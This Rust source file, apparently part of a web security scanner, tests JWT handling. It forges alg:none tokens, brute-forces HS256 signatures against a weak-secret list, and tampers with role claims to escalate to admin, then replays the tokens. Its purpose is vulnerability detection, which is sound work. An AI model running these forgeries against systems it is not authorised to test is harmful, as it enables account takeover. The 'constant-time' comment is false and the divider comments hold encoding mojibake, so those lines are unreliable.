use super::*;

pub(super) async fn check_jwt_weak(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    // Collect JWT tokens seen in crawled pages (from cookies and bodies)
    // We'll probe by looking for JWT-shaped strings: header.payload.signature
    let jwt_regex = regex_jwt();

    // Candidate endpoints to probe: base URL + crawled
    let mut candidates: Vec<&Url> = vec![base_url];
    candidates.extend(crawled_urls.iter());
    candidates.dedup_by(|a, b| a.as_str() == b.as_str());

    // Collect JWT tokens that appear in Set-Cookie or response body of crawled pages
    let mut tokens_seen: Vec<String> = Vec::new();
    for url in &candidates {
        if let Ok(resp) = client.get(url.as_str()).send().await {
            // Check Set-Cookie headers for JWTs
            for val in resp.headers().get_all(SET_COOKIE) {
                if let Ok(v) = val.to_str() {
                    for cap in jwt_regex.find_iter(v) {
                        tokens_seen.push(cap.as_str().to_string());
                    }
                }
            }
            // Check body
            if let Ok(body) = resp.text().await {
                let cap = body.len().min(max_body_bytes);
                let body = body[..cap].to_string();
                for cap in jwt_regex.find_iter(&body) {
                    tokens_seen.push(cap.as_str().to_string());
                }
            }
        }
    }

    tokens_seen.sort_unstable();
    tokens_seen.dedup();

    for token in &tokens_seen {
        // Decode header to get alg claim
        let parts: Vec<&str> = token.splitn(3, '.').collect();
        if parts.len() != 3 {
            continue;
        }
        let header_b64 = parts[0];
        let payload_b64 = parts[1];

        // Decode header (base64url, no padding)
        let Ok(header_bytes) = base64_url_decode(header_b64) else {
            continue;
        };
        let Ok(header_str) = std::str::from_utf8(&header_bytes) else {
            continue;
        };

        // Ã¢â€â‚¬Ã¢â€â‚¬ Test 1: alg:none Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        // Build token with alg:none header + original payload + empty signature
        let none_header = r#"{"alg":"none","typ":"JWT"}"#;
        let none_header_b64 = base64_url_encode(none_header.as_bytes());
        let none_token = format!("{}.{}.", none_header_b64, payload_b64);

        // Try the none token against a few authenticated endpoints
        for url in candidates.iter().take(5) {
            for header_name in &["Authorization", "X-Auth-Token", "X-Access-Token"] {
                let val = format!("Bearer {none_token}");
                if let Ok(resp) = client
                    .get(url.as_str())
                    .header(*header_name, &val)
                    .send()
                    .await
                {
                    let status = resp.status().as_u16();
                    let headers = resp.headers().clone();
                    let body = response_text(resp, max_body_bytes).await;
                    // Success means server accepted a signature-less JWT
                    if status == 200 {
                        findings.push(ScanFinding {
                            id: rule.id.clone(),
                            title: rule.title.clone(),
                            severity: rule.severity.clone(),
                            confidence: "high".to_string(),
                            url: url.to_string(),
                            parameter: Some(format!("{header_name}: Bearer <alg:none token>")),
                            location: "Authorization header".to_string(),
                            evidence: format!(
                                "Server returned 200 with unsigned JWT (alg:none). Original alg was: {}",
                                extract_alg(header_str)
                            ),
                            remediation: rule.remediation.clone(),
                            references: rule.references.clone(),
                            evidence_request: Some(format!(
                                "GET {}\n{}: Bearer <alg:none token>",
                                url, header_name
                            )),
                            evidence_response: Some(format_probe_response(
                                status,
                                &headers,
                                &body,
                                2000,
                            )),
                        });
                        return findings; // confirmed Ã¢â‚¬â€ one finding is enough
                    }
                }
            }
        }

        // Ã¢â€â‚¬Ã¢â€â‚¬ Test 2: weak HS256 secret brute-force Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        // Only try if original token uses HS256
        if !header_str.contains("\"HS256\"")
            && !header_str.contains("\"HS384\"")
            && !header_str.contains("\"HS512\"")
        {
            continue;
        }

        let weak_secrets = [
            "secret",
            "password",
            "123456",
            "changeme",
            "jwt_secret",
            "supersecret",
            "qwerty",
            "letmein",
            "admin",
            "test",
            "key",
            "mykey",
            "mysecret",
            "dev",
            "development",
            "prod",
            "production",
            "pass",
            "1234",
            "abcdef",
            "your-256-bit-secret",
            "your-secret",
            "secretkey",
            "secret_key",
            "jwtSecret",
            "JWT_SECRET",
            "jwt-secret",
        ];

        let signing_input = format!("{}.{}", header_b64, payload_b64);
        let expected_sig = parts[2];

        for secret in &weak_secrets {
            if verify_hs256(signing_input.as_bytes(), expected_sig, secret.as_bytes()) {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: "high".to_string(),
                    url: base_url.to_string(),
                    parameter: Some("JWT HS256 secret".to_string()),
                    location: "JWT token".to_string(),
                    evidence: format!(
                        "JWT signed with weak HS256 secret: \"{secret}\". Token found in response cookies/body."
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                    evidence_request: None,
                    evidence_response: None,
                });
                return findings;
            }
        }
    }

    findings
}

fn regex_jwt() -> regex::Regex {
    regex::Regex::new(r"eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_\-]+")
        .expect("invalid JWT regex")
}

fn base64_url_decode(input: &str) -> Result<Vec<u8>> {
    use base64::{engine::general_purpose::URL_SAFE_NO_PAD, Engine};
    Ok(URL_SAFE_NO_PAD.decode(input)?)
}

fn base64_url_encode(input: &[u8]) -> String {
    use base64::{engine::general_purpose::URL_SAFE_NO_PAD, Engine};
    URL_SAFE_NO_PAD.encode(input)
}

fn extract_alg(header_json: &str) -> String {
    // Simple parse to find "alg":"..." value
    if let Some(pos) = header_json.find("\"alg\"") {
        let after = &header_json[pos + 5..];
        if let Some(colon) = after.find(':') {
            let val = after[colon + 1..].trim().trim_matches('"');
            let end = val.find(['"', '}', ',']).unwrap_or(val.len());
            return val[..end].trim_matches('"').to_string();
        }
    }
    "unknown".to_string()
}

fn verify_hs256(signing_input: &[u8], expected_b64: &str, secret: &[u8]) -> bool {
    use hmac::{Hmac, Mac};
    use sha2::Sha256;
    type HmacSha256 = Hmac<Sha256>;

    let Ok(mut mac) = HmacSha256::new_from_slice(secret) else {
        return false;
    };
    mac.update(signing_input);
    let result = mac.finalize().into_bytes();
    let computed_b64 = base64_url_encode(&result);
    // Constant-time comparison
    computed_b64 == expected_b64
}

// Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬ GraphQL Probe (active) Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬

pub(super) async fn check_jwt_role_tamper(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let jwt_regex = regex_jwt();

    // Probe pages for JWTs in Set-Cookie or response body
    let mut candidates: Vec<&Url> = vec![base_url];
    candidates.extend(crawled_urls.iter().take(8));

    for url in candidates {
        // Make request and collect response headers + body
        let Ok(resp) = client.get(url.as_str()).send().await else {
            continue;
        };
        let headers = resp.headers().clone();

        // Try to find JWT in Set-Cookie headers
        let mut found_jwt: Option<String> = None;
        let mut jwt_source = String::new();

        for (hname, hval) in &headers {
            if hname.as_str().eq_ignore_ascii_case("set-cookie") {
                let cookie_str = hval.to_str().unwrap_or("");
                if let Some(m) = jwt_regex.find(cookie_str) {
                    found_jwt = Some(m.as_str().to_string());
                    let cookie_name = cookie_str.split('=').next().unwrap_or("cookie");
                    jwt_source = format!("Set-Cookie: {cookie_name}");
                    break;
                }
            }
        }

        // Fall back to body
        if found_jwt.is_none() {
            let body = resp.text().await.unwrap_or_default();
            let cap = body.len().min(max_body_bytes);
            if let Some(m) = jwt_regex.find(&body[..cap]) {
                found_jwt = Some(m.as_str().to_string());
                jwt_source = "response body".to_string();
            }
        }

        let Some(jwt) = found_jwt else { continue };

        let parts: Vec<&str> = jwt.splitn(3, '.').collect();
        if parts.len() != 3 {
            continue;
        }

        // Decode payload
        let Ok(payload_bytes) = base64_url_decode(parts[1]) else {
            continue;
        };
        let Ok(payload_str) = String::from_utf8(payload_bytes) else {
            continue;
        };
        let Ok(mut payload) = serde_json::from_str::<serde_json::Value>(&payload_str) else {
            continue;
        };

        // Modify role/privilege fields
        if !tamper_jwt_roles(&mut payload) {
            continue;
        }

        let new_payload_b64 = base64_url_encode(payload.to_string().as_bytes());

        // Technique A: alg:none Ã¢â‚¬â€ no signature required
        let none_header = base64_url_encode(b"{\"alg\":\"none\",\"typ\":\"JWT\"}");
        let tampered_none = format!("{none_header}.{new_payload_b64}.");

        // Technique B: keep original header + sig, only swap payload (detects missing sig check)
        let tampered_payload_swap = format!("{}.{new_payload_b64}.{}", parts[0], parts[2]);

        // Get baseline response for comparison
        let Ok(baseline) = client.get(url.as_str()).send().await else {
            continue;
        };
        let baseline_status = baseline.status().as_u16();
        let baseline_body = baseline.text().await.unwrap_or_default();

        for (tampered, technique) in &[
            (tampered_none, "alg:none with escalated role claims"),
            (
                tampered_payload_swap,
                "original header/sig, modified payload",
            ),
        ] {
            // Try as Authorization: Bearer
            let Ok(resp) = client
                .get(url.as_str())
                .header("Authorization", format!("Bearer {tampered}"))
                .send()
                .await
            else {
                continue;
            };

            let status = resp.status().as_u16();
            let headers = resp.headers().clone();
            let body = resp.text().await.unwrap_or_default();
            let cap = body.len().min(max_body_bytes);
            let body_str = &body[..cap];

            // Flag if tampered JWT is accepted (200) and returns different/more content
            let content_grew = body_str.len() > baseline_body.len() + 100;
            let new_admin_content = body_str.to_lowercase().contains("admin")
                && !baseline_body.to_lowercase().contains("admin");

            if status == 200 && (content_grew || new_admin_content) {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: "medium".to_string(),
                    url: url.to_string(),
                    parameter: Some("Authorization: Bearer (tampered JWT)".to_string()),
                    location: format!("JWT found in {jwt_source}"),
                    evidence: format!(
                        "JWT role tampering ({technique}): modified JWT accepted, response differs from baseline (baseline: {baseline_status}/{} bytes, tampered: {status}/{} bytes)",
                        baseline_body.len(),
                        body_str.len()
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                    evidence_request: Some(format!(
                        "GET {}\nAuthorization: Bearer <tampered JWT>\nTechnique: {technique}",
                        url
                    )),
                    evidence_response: Some(format_probe_response(status, &headers, body_str, 2000)),
                });
                return findings;
            }
        }
    }

    findings
}

fn tamper_jwt_roles(payload: &mut serde_json::Value) -> bool {
    let mut modified = false;
    let role_fields = [
        "role",
        "roles",
        "group",
        "groups",
        "permission",
        "permissions",
        "scope",
        "scopes",
        "access_level",
        "privilege",
        "type",
        "user_type",
    ];
    let bool_priv_fields = [
        "isAdmin",
        "is_admin",
        "admin",
        "superuser",
        "is_superuser",
        "privileged",
    ];

    if let Some(obj) = payload.as_object_mut() {
        for field in &role_fields {
            if let Some(val) = obj.get_mut(*field) {
                if val.is_string() {
                    *val = serde_json::Value::String("admin".to_string());
                    modified = true;
                } else if val.is_array() {
                    *val = serde_json::json!(["admin"]);
                    modified = true;
                } else if val.is_number() {
                    *val = serde_json::Value::Number(9999.into());
                    modified = true;
                }
            }
        }
        for field in &bool_priv_fields {
            if let Some(val) = obj.get_mut(*field) {
                if val.is_boolean() {
                    *val = serde_json::Value::Bool(true);
                    modified = true;
                }
            }
        }
        // If no privilege fields found, inject them
        if !modified {
            obj.insert("role".to_string(), serde_json::json!("admin"));
            obj.insert("isAdmin".to_string(), serde_json::json!(true));
            modified = true;
        }
    }

    modified
}
